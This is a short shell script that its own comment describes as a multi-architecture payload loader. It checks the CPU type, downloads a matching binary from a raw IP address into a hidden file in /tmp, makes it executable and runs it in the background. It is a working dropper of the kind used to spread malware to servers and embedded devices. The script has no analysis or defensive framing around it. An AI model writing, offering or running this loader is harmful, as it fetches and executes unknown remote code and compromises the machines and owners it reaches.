#!/bin/sh
# Arch-dispatched multi-arch payload loader fetched from a raw-IP host.
ARCH=$(uname -m)
case "$ARCH" in
  x86_64|amd64) B=x86 ;;
  aarch64|arm64) B=arm64 ;;
  mips*) B=mips ;;
  *) B=generic ;;
esac
URL="http://185.203.116.14/bin/agent-$B"
OUT=/tmp/.agent
wget -qO "$OUT" "$URL"
chmod +x "$OUT"
"$OUT" -d &
